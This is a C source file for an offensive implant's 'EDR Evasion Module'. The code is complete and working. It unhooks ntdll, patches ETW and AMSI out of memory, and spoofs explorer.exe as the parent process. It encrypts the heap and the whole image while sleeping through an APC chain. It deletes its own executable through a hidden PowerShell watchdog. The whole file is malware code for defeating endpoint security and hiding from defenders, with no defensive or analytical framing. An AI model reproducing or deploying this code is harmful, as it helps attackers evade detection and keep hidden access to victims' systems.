/**
 * PhantomImplant - EDR Evasion Module
 *
 * Three core techniques:
 *   1. NTDLL Unhooking  - Map clean ntdll from disk, overwrite hooked .text section
 *   2. ETW Bypass       - Patch EtwEventWrite/Full + NtTraceEvent SSN
 *   3. AMSI Bypass      - Patch AmsiOpenSession + AmsiScanBuffer (je -> jne)
 *
 * Based on: standard Windows evasion techniques
 */

#include "evasion.h"
#include "api.h"
#include "callstack.h"
#include "syscalls.h"
#include <bcrypt.h>
#include <tlhelp32.h>
#include <stdio.h>

// =============================================
// Opcodes
// =============================================
#define x64_RET_OPCODE      0xC3
#define x64_INT3_OPCODE     0xCC
#define x64_JE_OPCODE       0x74
#define x64_JNE_OPCODE      0x75
#define x64_MOV_OPCODE      0xB8
#define x64_SYSCALL_SIZE    0x20

// =============================================
// 1. NTDLL UNHOOKING (from disk via mapped file)
// =============================================

// Get local ntdll base from PEB (second module in load order)
static PVOID FetchLocalNtdllBase(VOID) {
#ifdef _WIN64
    PPEB pPeb = (PPEB)__readgsqword(0x60);
#elif _WIN32
    PPEB pPeb = (PPEB)__readfsdword(0x30);
#endif
    PLDR_DATA_TABLE_ENTRY pLdr = (PLDR_DATA_TABLE_ENTRY)((PBYTE)pPeb->Ldr->InMemoryOrderModuleList.Flink->Flink - 0x10);
    return pLdr->DllBase;
}

// Map clean ntdll from disk using SEC_IMAGE_NO_EXECUTE (no kernel callback)
static BOOL MapNtdllFromDisk(OUT PVOID* ppNtdllBuf) {
    HANDLE hFile = NULL, hSection = NULL;
    CHAR cWinPath[MAX_PATH / 2] = { 0 };
    CHAR cNtdllPath[MAX_PATH] = { 0 };
    PBYTE pBuf = NULL;

    if (GetWindowsDirectoryA(cWinPath, sizeof(cWinPath)) == 0)
        goto _Fail;

    sprintf(cNtdllPath, "%s\\System32\\NTDLL.DLL", cWinPath);

    hFile = CreateFileA(cNtdllPath, GENERIC_READ, FILE_SHARE_READ, NULL, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
    if (hFile == INVALID_HANDLE_VALUE)
        goto _Fail;

    // SEC_IMAGE_NO_EXECUTE: maps as image but doesn't trigger PsSetLoadImageNotifyRoutine
    hSection = CreateFileMappingA(hFile, NULL, PAGE_READONLY | SEC_IMAGE_NO_EXECUTE, 0, 0, NULL);
    if (!hSection)
        goto _Fail;

    pBuf = (PBYTE)MapViewOfFile(hSection, FILE_MAP_READ, 0, 0, 0);
    if (!pBuf)
        goto _Fail;

    *ppNtdllBuf = pBuf;
    CloseHandle(hFile);
    CloseHandle(hSection);
    return TRUE;

_Fail:
    if (hFile && hFile != INVALID_HANDLE_VALUE) CloseHandle(hFile);
    if (hSection) CloseHandle(hSection);
    return FALSE;
}

// Replace hooked .text section with clean one
static BOOL ReplaceNtdllTxtSection(IN PVOID pUnhookedNtdll) {
    PVOID pLocalNtdll = FetchLocalNtdllBase();

    PIMAGE_DOS_HEADER pDosHdr = (PIMAGE_DOS_HEADER)pLocalNtdll;
    if (pDosHdr->e_magic != IMAGE_DOS_SIGNATURE) return FALSE;

    PIMAGE_NT_HEADERS pNtHdrs = (PIMAGE_NT_HEADERS)((PBYTE)pLocalNtdll + pDosHdr->e_lfanew);
    if (pNtHdrs->Signature != IMAGE_NT_SIGNATURE) return FALSE;

    PVOID  pLocalTxt  = NULL;
    PVOID  pCleanTxt  = NULL;
    SIZE_T sTxtSize   = 0;

    PIMAGE_SECTION_HEADER pSecHdr = IMAGE_FIRST_SECTION(pNtHdrs);
    for (int i = 0; i < pNtHdrs->FileHeader.NumberOfSections; i++) {
        if ((*(ULONG*)pSecHdr[i].Name | 0x20202020) == 'xet.') {
            pLocalTxt = (PVOID)((ULONG_PTR)pLocalNtdll + pSecHdr[i].VirtualAddress);
            pCleanTxt = (PVOID)((ULONG_PTR)pUnhookedNtdll + pSecHdr[i].VirtualAddress);
            sTxtSize  = pSecHdr[i].Misc.VirtualSize;
            break;
        }
    }

    if (!pLocalTxt || !pCleanTxt || !sTxtSize)
        return FALSE;

    DWORD dwOld = 0;
    if (!VirtualProtect(pLocalTxt, sTxtSize, PAGE_EXECUTE_WRITECOPY, &dwOld))
        return FALSE;

    memcpy(pLocalTxt, pCleanTxt, sTxtSize);

    if (!VirtualProtect(pLocalTxt, sTxtSize, dwOld, &dwOld))
        return FALSE;

    return TRUE;
}

BOOL UnhookNtdll(VOID) {
    PVOID pCleanNtdll = NULL;

    if (!MapNtdllFromDisk(&pCleanNtdll))
        return FALSE;

    BOOL bResult = ReplaceNtdllTxtSection(pCleanNtdll);
    UnmapViewOfFile(pCleanNtdll);
    return bResult;
}

// =============================================
// 2. ETW BYPASS
// =============================================

// Patch EtwEventWrite or EtwEventWriteFull with xor eax,eax; ret
static BOOL PatchEtwFunc(LPCSTR szFuncName) {
    PBYTE pFunc = (PBYTE)GetProcAddress(GetModuleHandleA("ntdll.dll"), szFuncName);
    if (!pFunc) return FALSE;

    BYTE patch[] = { 0x33, 0xC0, 0xC3 }; // xor eax, eax; ret
    DWORD dwOld = 0;

    if (!VirtualProtect(pFunc, sizeof(patch), PAGE_EXECUTE_READWRITE, &dwOld))
        return FALSE;

    memcpy(pFunc, patch, sizeof(patch));

    if (!VirtualProtect(pFunc, sizeof(patch), dwOld, &dwOld))
        return FALSE;

    return TRUE;
}

// Patch NtTraceEvent SSN with dummy value
static BOOL PatchNtTraceEventSSN(VOID) {
    PBYTE pFunc = (PBYTE)GetProcAddress(GetModuleHandleA("ntdll.dll"), "NtTraceEvent");
    if (!pFunc) return FALSE;

    PBYTE pSSN = NULL;
    for (int i = 0; i < x64_SYSCALL_SIZE; i++) {
        if (pFunc[i] == x64_MOV_OPCODE) {
            pSSN = &pFunc[i + 1];
            break;
        }
        if (pFunc[i] == x64_RET_OPCODE || pFunc[i] == 0x0F)
            return FALSE;
    }
    if (!pSSN) return FALSE;

    DWORD dwOld = 0;
    if (!VirtualProtect(pSSN, sizeof(DWORD), PAGE_EXECUTE_READWRITE, &dwOld))
        return FALSE;

    *(PDWORD)pSSN = 0x000000FF; // Dummy SSN → STATUS_INVALID_PARAMETER

    if (!VirtualProtect(pSSN, sizeof(DWORD), dwOld, &dwOld))
        return FALSE;

    return TRUE;
}

BOOL PatchEtw(VOID) {
    BOOL b1 = PatchEtwFunc("EtwEventWrite");
    BOOL b2 = PatchEtwFunc("EtwEventWriteFull");
    BOOL b3 = PatchNtTraceEventSSN();
    return b1 || b2 || b3; // Success if at least one patch worked
}

// =============================================
// 3. AMSI BYPASS
// =============================================

// Verify a je instruction actually jumps to mov eax, E_INVALIDARG
static BOOL VerifyJeTarget(PBYTE pAddr) {
    if (*pAddr != x64_JE_OPCODE) return FALSE;
    BYTE bOffset = *(pAddr + 1);
    PBYTE pTarget = pAddr + 2 + bOffset;
    return *pTarget == x64_MOV_OPCODE;
}

// Generic: find last ret, search upward for verified je, patch to jne
static BOOL PatchFuncJeToJne(PBYTE pFunc) {
    if (!pFunc) return FALSE;

    DWORD i = 0;
    // Find last ret (followed by int3 int3)
    while (1) {
        if (pFunc[i] == x64_RET_OPCODE && pFunc[i + 1] == x64_INT3_OPCODE && pFunc[i + 2] == x64_INT3_OPCODE)
            break;
        i++;
        if (i > 0x1000) return FALSE; // Safety limit
    }

    // Search upward for verified je instruction
    PBYTE pTarget = NULL;
    while (i) {
        if (VerifyJeTarget(&pFunc[i])) {
            pTarget = &pFunc[i];
            break;
        }
        i--;
    }
    if (!pTarget) return FALSE;

    // Patch je (0x74) → jne (0x75)
    DWORD dwOld = 0;
    if (!VirtualProtect(pTarget, 1, PAGE_EXECUTE_READWRITE, &dwOld))
        return FALSE;
    *pTarget = x64_JNE_OPCODE;
    if (!VirtualProtect(pTarget, 1, dwOld, &dwOld))
        return FALSE;

    return TRUE;
}

BOOL PatchAmsi(VOID) {
    // amsi.dll may not be loaded yet — load it
    HMODULE hAmsi = LoadLibraryA("amsi.dll");
    if (!hAmsi) return TRUE; // No AMSI = nothing to patch (success)

    BOOL b1 = PatchFuncJeToJne((PBYTE)GetProcAddress(hAmsi, "AmsiOpenSession"));
    BOOL b2 = PatchFuncJeToJne((PBYTE)GetProcAddress(hAmsi, "AmsiScanBuffer"));

    // WldpQueryDynamicCodeTrust (optional, in wldp.dll)
    HMODULE hWldp = LoadLibraryA("wldp.dll");
    BOOL b3 = FALSE;
    if (hWldp)
        b3 = PatchFuncJeToJne((PBYTE)GetProcAddress(hWldp, "WldpQueryDynamicCodeTrust"));

    return b1 || b2;
}

// =============================================
// Run all evasion techniques
// =============================================
BOOL RunAllEvasion(VOID) {
    BOOL bNtdll = UnhookNtdll();
    BOOL bEtw   = PatchEtw();
    BOOL bAmsi  = PatchAmsi();
    return bNtdll && bEtw && bAmsi;
}

// =============================================
// 4. PPID SPOOFING
// Open explorer.exe with PROCESS_CREATE_PROCESS so it can be used
// as the spoofed parent in STARTUPINFOEXA attribute lists.
// =============================================
HANDLE GetSpoofParentHandle(VOID) {
    HANDLE hParent = NULL;
    PROCESSENTRY32W pe = { .dwSize = sizeof(PROCESSENTRY32W) };
    HANDLE hSnap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (hSnap == INVALID_HANDLE_VALUE)
        return NULL;

    if (Process32FirstW(hSnap, &pe)) {
        do {
            if (_wcsicmp(pe.szExeFile, L"explorer.exe") == 0) {
                hParent = OpenProcess(PROCESS_CREATE_PROCESS, FALSE, pe.th32ProcessID);
                break;
            }
        } while (Process32NextW(hSnap, &pe));
    }
    CloseHandle(hSnap);
    return hParent;
}

// Create a process with PPID spoofing (explorer.exe) and BlockDLLs policy.
BOOL CreateProcessSpoofed(IN LPCSTR lpApplicationName, IN LPSTR lpCommandLine,
                          IN DWORD dwCreationFlags, OUT PROCESS_INFORMATION* pPi) {
    STARTUPINFOEXA si;
    ZeroMemory(&si, sizeof(si));
    si.StartupInfo.cb = sizeof(STARTUPINFOEXA);

    HANDLE hParent = GetSpoofParentHandle();
    SIZE_T attrSize = 0;
    InitializeProcThreadAttributeList(NULL, 2, 0, &attrSize);
    PPROC_THREAD_ATTRIBUTE_LIST pAttr = (PPROC_THREAD_ATTRIBUTE_LIST)HeapAlloc(
        GetProcessHeap(), HEAP_ZERO_MEMORY, attrSize ? attrSize : 1);
    BOOL bAttrOk = FALSE;
    if (pAttr && InitializeProcThreadAttributeList(pAttr, hParent ? 2 : 1, 0, &attrSize)) {
        bAttrOk = TRUE;
        if (hParent) {
            UpdateProcThreadAttribute(pAttr, 0, PROC_THREAD_ATTRIBUTE_PARENT_PROCESS,
                                      &hParent, sizeof(HANDLE), NULL, NULL);
        }
        DWORD64 dwMitigation = PROCESS_CREATION_MITIGATION_POLICY_BLOCK_NON_MICROSOFT_BINARIES_ALWAYS_ON;
        UpdateProcThreadAttribute(pAttr, 0, PROC_THREAD_ATTRIBUTE_MITIGATION_POLICY,
                                  &dwMitigation, sizeof(dwMitigation), NULL, NULL);
        si.lpAttributeList = pAttr;
    }

    BOOL bOk = CreateProcessA(lpApplicationName, lpCommandLine, NULL, NULL, FALSE,
                              dwCreationFlags | EXTENDED_STARTUPINFO_PRESENT, NULL, NULL,
                              &si.StartupInfo, pPi);
    if (!bOk) {
        // Fallback: plain process creation without attributes
        ZeroMemory(&si, sizeof(si));
        si.StartupInfo.cb = sizeof(STARTUPINFOEXA);
        bOk = CreateProcessA(lpApplicationName, lpCommandLine, NULL, NULL, FALSE,
                             dwCreationFlags, NULL, NULL, &si.StartupInfo, pPi);
    }

    if (bAttrOk) DeleteProcThreadAttributeList(pAttr);
    if (pAttr) HeapFree(GetProcessHeap(), 0, pAttr);
    if (hParent) CloseHandle(hParent);
    return bOk;
}

// =============================================
// 5. SLEEP MASKING (Heap Encryption)
// XOR-encrypt all live blocks on the implant's private heap before sleeping.
// Using a private heap (not GetProcessHeap) avoids corrupting CRT internals.
// Call ImplantHeapInit() once at startup, then use ImplantAlloc/ImplantFree
// for all implant allocations that should be masked during sleep.
// =============================================

static HANDLE g_hImplantHeap = NULL;

BOOL ImplantHeapInit(VOID) {
    g_hImplantHeap = HeapCreate(0, 0, 0);
    return (g_hImplantHeap != NULL);
}

PVOID ImplantAlloc(SIZE_T size) {
    if (!g_hImplantHeap) return HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, size);
    return HeapAlloc(g_hImplantHeap, HEAP_ZERO_MEMORY, size);
}

VOID ImplantFree(PVOID ptr) {
    if (!g_hImplantHeap || !ptr) return;
    HeapFree(g_hImplantHeap, 0, ptr);
}

// Unhooked waitable-timer wait used when the Foliage APC chain is unavailable
static VOID TimerSleep(DWORD dwMs) {
#ifndef CREATE_WAITABLE_TIMER_HIGH_RESOLUTION
#define CREATE_WAITABLE_TIMER_HIGH_RESOLUTION 0x00000002
#endif
    HANDLE hTimer = CreateWaitableTimerExW(NULL, NULL,
                        CREATE_WAITABLE_TIMER_HIGH_RESOLUTION, TIMER_ALL_ACCESS);
    if (!hTimer)
        hTimer = CreateWaitableTimerW(NULL, TRUE, NULL);

    if (hTimer) {
        LARGE_INTEGER liDue;
        liDue.QuadPart = -((LONGLONG)dwMs * 10000);  // relative, 100ns units
        if (SetWaitableTimer(hTimer, &liDue, 0, NULL, NULL, FALSE))
            WaitForSingleObject(hTimer, INFINITE);
        CloseHandle(hTimer);
    } else {
        SpoofedSleep(dwMs);
    }
}

VOID MaskedSleep(DWORD dwMs) {
    BYTE bKey = 0;
    BCryptGenRandom(NULL, &bKey, 1, BCRYPT_USE_SYSTEM_PREFERRED_RNG);
    if (bKey == 0) bKey = 0xAB; // ensure non-zero key

    HANDLE hHeap = g_hImplantHeap ? g_hImplantHeap : GetProcessHeap();
    PROCESS_HEAP_ENTRY he = { 0 };

    HeapLock(hHeap);
    while (HeapWalk(hHeap, &he)) {
        if ((he.wFlags & PROCESS_HEAP_ENTRY_BUSY) && he.cbData > 0) {
            PBYTE p = (PBYTE)he.lpData;
            for (SIZE_T i = 0; i < he.cbData; i++)
                p[i] ^= bKey;
        }
    }
    HeapUnlock(hHeap);

    if (!FoliageSleep(dwMs))
        TimerSleep(dwMs);

    ZeroMemory(&he, sizeof(he));
    HeapLock(hHeap);
    while (HeapWalk(hHeap, &he)) {
        if ((he.wFlags & PROCESS_HEAP_ENTRY_BUSY) && he.cbData > 0) {
            PBYTE p = (PBYTE)he.lpData;
            for (SIZE_T i = 0; i < he.cbData; i++)
                p[i] ^= bKey;
        }
    }
    HeapUnlock(hHeap);
}

// =============================================
// 6. FOLIAGE SLEEP OBFUSCATION
// Encrypts the entire implant image with RC4 (SystemFunction032) and delays
// execution via an APC chain, so the payload is concealed in memory during
// sleep. The obfuscation chain runs in a separate thread and terminates it.
// =============================================

typedef VOID (NTAPI* FOLIAGE_APC_ROUTINE)(PVOID, PVOID, PVOID);
typedef NTSTATUS (NTAPI* FOLIAGE_NTCREATEEVENT)(PHANDLE, ACCESS_MASK, PVOID, ULONG, BOOLEAN);
typedef NTSTATUS (NTAPI* FOLIAGE_NTCREATETHREADEX)(PHANDLE, ACCESS_MASK, PVOID, HANDLE, PVOID, PVOID, ULONG, SIZE_T, SIZE_T, SIZE_T, PVOID);
typedef NTSTATUS (NTAPI* FOLIAGE_NTGETCONTEXT)(HANDLE, PCONTEXT);
typedef NTSTATUS (NTAPI* FOLIAGE_NTWAIT)(HANDLE, BOOLEAN, PLARGE_INTEGER);
typedef NTSTATUS (NTAPI* FOLIAGE_NTSIGNALWAIT)(HANDLE, HANDLE, BOOLEAN, PLARGE_INTEGER);
typedef NTSTATUS (NTAPI* FOLIAGE_NTQUEUEAPC)(HANDLE, FOLIAGE_APC_ROUTINE, PVOID, PVOID, PVOID);
typedef NTSTATUS (NTAPI* FOLIAGE_NTALERTRESUME)(HANDLE, PULONG);

typedef struct _FOLIAGE_API {
    FOLIAGE_NTCREATEEVENT     NtCreateEvent;
    FOLIAGE_NTCREATETHREADEX  NtCreateThreadEx;
    FOLIAGE_NTGETCONTEXT      NtGetContextThread;
    FOLIAGE_NTWAIT            NtWaitForSingleObject;
    FOLIAGE_NTSIGNALWAIT      NtSignalAndWaitForSingleObject;
    FOLIAGE_NTQUEUEAPC       NtQueueApcThread;
    FOLIAGE_NTALERTRESUME     NtAlertResumeThread;
    PVOID                     NtContinue;
    PVOID                     NtTestAlert;
    PVOID                     SystemFunction032;
} FOLIAGE_API, *PFOLIAGE_API;

// Per-section protections captured before sleeping, so the APC chain can
// restore the exact original protections after decrypting the image instead
// of leaving every section (including .data) read-only.
typedef struct _IMAGE_SECTION_PROT {
    PVOID  pBase;
    SIZE_T sSize;
    DWORD  dwProt;
} IMAGE_SECTION_PROT;

#define MAX_IMAGE_SECTIONS 32
static IMAGE_SECTION_PROT g_ImageSections[MAX_IMAGE_SECTIONS];
static DWORD g_dwImageSectionCount = 0;

static VOID CaptureImageProtections(PVOID pImageBase) {
    g_dwImageSectionCount = 0;

    PIMAGE_DOS_HEADER pDos = (PIMAGE_DOS_HEADER)pImageBase;
    if (pDos->e_magic != IMAGE_DOS_SIGNATURE) return;
    PIMAGE_NT_HEADERS pNt = (PIMAGE_NT_HEADERS)((PBYTE)pImageBase + pDos->e_lfanew);
    if (pNt->Signature != IMAGE_NT_SIGNATURE) return;

    // PE headers first
    MEMORY_BASIC_INFORMATION mbi = { 0 };
    if (VirtualQuery(pImageBase, &mbi, sizeof(mbi))) {
        DWORD dwProt = mbi.Protect & 0xFF;
        if (dwProt != 0 && dwProt != PAGE_NOACCESS) {
            g_ImageSections[g_dwImageSectionCount].pBase = pImageBase;
            g_ImageSections[g_dwImageSectionCount].sSize = pNt->OptionalHeader.SizeOfHeaders;
            g_ImageSections[g_dwImageSectionCount].dwProt = dwProt;
            g_dwImageSectionCount++;
        }
    }

    PIMAGE_SECTION_HEADER pSec = IMAGE_FIRST_SECTION(pNt);
    for (WORD i = 0; i < pNt->FileHeader.NumberOfSections && g_dwImageSectionCount < MAX_IMAGE_SECTIONS; i++) {
        SIZE_T sSize = pSec[i].Misc.VirtualSize;
        if (sSize == 0) continue;
        PVOID pBase = (PVOID)((PBYTE)pImageBase + pSec[i].VirtualAddress);
        ZeroMemory(&mbi, sizeof(mbi));
        if (!VirtualQuery(pBase, &mbi, sizeof(mbi))) continue;
        DWORD dwProt = mbi.Protect & 0xFF;
        if (dwProt == 0 || dwProt == PAGE_NOACCESS) continue;
        g_ImageSections[g_dwImageSectionCount].pBase = pBase;
        g_ImageSections[g_dwImageSectionCount].sSize = sSize;
        g_ImageSections[g_dwImageSectionCount].dwProt = dwProt;
        g_dwImageSectionCount++;
    }
}

static BOOL FoliageInitApi(PFOLIAGE_API pApi) {
    HMODULE hNtdll = GetModuleHandleA("ntdll.dll");
    if (!hNtdll)
        return FALSE;

    pApi->NtCreateEvent                = (FOLIAGE_NTCREATEEVENT)GetProcAddress(hNtdll, "NtCreateEvent");
    pApi->NtCreateThreadEx             = (FOLIAGE_NTCREATETHREADEX)GetProcAddress(hNtdll, "NtCreateThreadEx");
    pApi->NtGetContextThread           = (FOLIAGE_NTGETCONTEXT)GetProcAddress(hNtdll, "NtGetContextThread");
    pApi->NtWaitForSingleObject        = (FOLIAGE_NTWAIT)GetProcAddress(hNtdll, "NtWaitForSingleObject");
    pApi->NtSignalAndWaitForSingleObject = (FOLIAGE_NTSIGNALWAIT)GetProcAddress(hNtdll, "NtSignalAndWaitForSingleObject");
    pApi->NtQueueApcThread             = (FOLIAGE_NTQUEUEAPC)GetProcAddress(hNtdll, "NtQueueApcThread");
    pApi->NtAlertResumeThread          = (FOLIAGE_NTALERTRESUME)GetProcAddress(hNtdll, "NtAlertResumeThread");
    pApi->NtContinue                   = GetProcAddress(hNtdll, "NtContinue");
    pApi->NtTestAlert                  = GetProcAddress(hNtdll, "NtTestAlert");
    pApi->SystemFunction032            = GetProcAddress(LoadLibraryA("Advapi32.dll"), "SystemFunction032");

    return TRUE;
}

// FoliageSleep obfuscates the whole image, sleeps via an APC chain, then
// deobfuscates. Returns FALSE if the chain cannot be built so the caller
// can use an alternative wait mechanism.
BOOL FoliageSleep(DWORD dwMs) {
    FOLIAGE_API api = { 0 };
    if (!FoliageInitApi(&api))
        return FALSE;

    NTSTATUS st          = 0;
    BOOL     bWaited     = FALSE;
    STRING   Key         = { 0 };
    STRING   Img         = { 0 };
    BYTE     Rnd[16]     = { 0 };
    CONTEXT  CtxInit     = { 0 };
    HANDLE   EvntSync    = NULL;
    HANDLE   Thread      = NULL;
    ULONG    Protect     = 0;
    CONTEXT* pCtx        = NULL;
    DWORD*   pOldProt    = NULL;

    BCryptGenRandom(NULL, Rnd, sizeof(Rnd), BCRYPT_USE_SYSTEM_PREFERRED_RNG);

    PVOID ImageBase = GetModuleHandleA(NULL);
    ULONG ImageSize = ((PIMAGE_NT_HEADERS)((UINT_PTR)ImageBase +
        ((PIMAGE_DOS_HEADER)ImageBase)->e_lfanew))->OptionalHeader.SizeOfImage;

    CaptureImageProtections(ImageBase);

    // Contexts live on the process heap: not the private heap that MaskedSleep
    // encrypts, and not the image that FoliageSleep encrypts.
    DWORD dwSections = g_dwImageSectionCount > 0 ? g_dwImageSectionCount : 1;
    DWORD dwCtxCount = 5 + dwSections + 1;   // fixed stages + restores + exit
    pCtx = (CONTEXT*)HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY,
                               sizeof(CONTEXT) * dwCtxCount);
    pOldProt = (DWORD*)HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY,
                                 sizeof(DWORD) * dwSections);
    if (!pCtx || !pOldProt) goto _out;

    Key.Buffer = (PCHAR)Rnd;    Key.Length = sizeof(Rnd);
    Img.Buffer = ImageBase;     Img.Length = ImageSize;

    // Synchronization event (SynchronizationEvent = 1)
    st = api.NtCreateEvent(&EvntSync, EVENT_ALL_ACCESS, NULL, 1, FALSE);
    if (st < 0) goto _out;

    // Suspended thread (CreateFlags = 1 = suspended)
    st = api.NtCreateThreadEx(&Thread, THREAD_ALL_ACCESS, NULL, GetCurrentProcess(),
                              NULL, NULL, 1, 0, 0x1000 * 20, 0x1000 * 20, NULL);
    if (st < 0) goto _out;

    CtxInit.ContextFlags = CONTEXT_FULL;
    st = api.NtGetContextThread(Thread, &CtxInit);
    if (st < 0) goto _out;

    // Return address after each APC = NtTestAlert (executes the next queued APC).
    *(PVOID*)CtxInit.Rsp = api.NtTestAlert;

    for (DWORD i = 0; i < dwCtxCount; i++)
        memcpy(&pCtx[i], &CtxInit, sizeof(CONTEXT));

    // [0] — wait for the start signal
    pCtx[0].Rip = (UINT_PTR)api.NtWaitForSingleObject;
    pCtx[0].Rcx = (UINT_PTR)EvntSync;
    pCtx[0].Rdx = FALSE;
    pCtx[0].R8  = 0;

    // [1] — make image writable
    pCtx[1].Rip = (UINT_PTR)VirtualProtect;
    pCtx[1].Rcx = (UINT_PTR)ImageBase;
    pCtx[1].Rdx = ImageSize;
    pCtx[1].R8  = PAGE_READWRITE;
    pCtx[1].R9  = (UINT_PTR)&Protect;

    // [2] — encrypt image (RC4)
    pCtx[2].Rip = (UINT_PTR)api.SystemFunction032;
    pCtx[2].Rcx = (UINT_PTR)&Img;
    pCtx[2].Rdx = (UINT_PTR)&Key;

    // [3] — delay (sleep)
    pCtx[3].Rip = (UINT_PTR)WaitForSingleObjectEx;
    pCtx[3].Rcx = (UINT_PTR)GetCurrentProcess();
    pCtx[3].Rdx = dwMs;
    pCtx[3].R8  = FALSE;

    // [4] — decrypt image
    pCtx[4].Rip = (UINT_PTR)api.SystemFunction032;
    pCtx[4].Rcx = (UINT_PTR)&Img;
    pCtx[4].Rdx = (UINT_PTR)&Key;

    // [5..] — restore original per-section protections. These call
    // VirtualProtect directly (reachable while the image is non-executable)
    // rather than a helper in the image, which would fail DEP here.
    if (g_dwImageSectionCount > 0) {
        for (DWORD i = 0; i < g_dwImageSectionCount; i++) {
            CONTEXT* c = &pCtx[5 + i];
            c->Rip = (UINT_PTR)VirtualProtect;
            c->Rcx = (UINT_PTR)g_ImageSections[i].pBase;
            c->Rdx = g_ImageSections[i].sSize;
            c->R8  = g_ImageSections[i].dwProt;
            c->R9  = (UINT_PTR)&pOldProt[i];
        }
    } else {
        CONTEXT* c = &pCtx[5];
        c->Rip = (UINT_PTR)VirtualProtect;
        c->Rcx = (UINT_PTR)ImageBase;
        c->Rdx = ImageSize;
        c->R8  = PAGE_EXECUTE_READ;
        c->R9  = (UINT_PTR)&pOldProt[0];
    }

    // last — exit the chain thread
    CONTEXT* pExit = &pCtx[dwCtxCount - 1];
    pExit->Rip = (UINT_PTR)ExitThread;
    pExit->Rcx = 0;

    // Queue the APC chain (NtContinue executes each context).
    for (DWORD i = 0; i < dwCtxCount; i++) {
        st = api.NtQueueApcThread(Thread, (FOLIAGE_APC_ROUTINE)api.NtContinue, &pCtx[i], 0, 0);
        if (st < 0) goto _out;
    }

    // Resume the thread and trigger the chain; wait for it to finish.
    st = api.NtAlertResumeThread(Thread, NULL);
    if (st >= 0) {
        bWaited = TRUE;   // chain owns the image; never double-sleep
        api.NtSignalAndWaitForSingleObject(EvntSync, Thread, TRUE, NULL);
    }

_out:
    if (Thread)    CloseHandle(Thread);
    if (EvntSync)  CloseHandle(EvntSync);
    if (pCtx)      HeapFree(GetProcessHeap(), 0, pCtx);
    if (pOldProt)  HeapFree(GetProcessHeap(), 0, pOldProt);
    return bWaited;
}

// =============================================
// 7. SELF-DELETE ON EXIT
// Rename the running executable immediately (hidden .tmp in the same
// directory) so the payload filename disappears from disk, try to mark it
// delete-pending, and otherwise launch a hidden watchdog that removes the
// renamed file once this process exits.
// =============================================
BOOL SelfDeleteOnExit(VOID) {
    CHAR szPath[MAX_PATH] = { 0 };
    if (!GetModuleFileNameA(NULL, szPath, MAX_PATH))
        return FALSE;

    DWORD dwPid = GetCurrentProcessId();
    CHAR szNew[MAX_PATH + 32] = { 0 };
    sprintf(szNew, "%s.%lu.tmp", szPath, dwPid);

    if (!MoveFileExA(szPath, szNew, MOVEFILE_REPLACE_EXISTING))
        return FALSE;
    SetFileAttributesA(szNew, FILE_ATTRIBUTE_HIDDEN);

    // Preferred: mark delete-pending (removed once the image handle closes)
    HANDLE hFile = CreateFileA(szNew, DELETE,
                               FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE,
                               NULL, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
    if (hFile != INVALID_HANDLE_VALUE) {
        FILE_DISPOSITION_INFORMATION fdi;
        fdi.DoDeleteFile = TRUE;
        IO_STATUS_BLOCK iosb = { 0 };
        SET_SYSCALL(g_Nt.NtSetInformationFile);
        NTSTATUS status = RunSyscall(hFile, &iosb, &fdi, sizeof(fdi), FileDispositionInformation);
        CloseHandle(hFile);
        if (status >= 0)
            return TRUE;
    }

    // Windows refuses delete-pending on a mapped running image; a hidden
    // watchdog waits for this PID to exit and then removes the renamed file.
    CHAR szCmd[MAX_PATH * 2 + 256] = { 0 };
    sprintf(szCmd,
        "powershell.exe -NoProfile -WindowStyle Hidden -Command "
        "\"Wait-Process -Id %lu -ErrorAction SilentlyContinue; "
        "Remove-Item -Force -LiteralPath '%s' -ErrorAction SilentlyContinue\"",
        dwPid, szNew);

    STARTUPINFOA si = { 0 };
    si.cb = sizeof(si);
    si.dwFlags = STARTF_USESHOWWINDOW;
    si.wShowWindow = SW_HIDE;
    PROCESS_INFORMATION pi = { 0 };
    BOOL bOk = CreateProcessA(NULL, szCmd, NULL, NULL, FALSE,
                              CREATE_NO_WINDOW, NULL, NULL, &si, &pi);
    if (bOk) {
        CloseHandle(pi.hThread);
        CloseHandle(pi.hProcess);
    }
    return bOk;
}
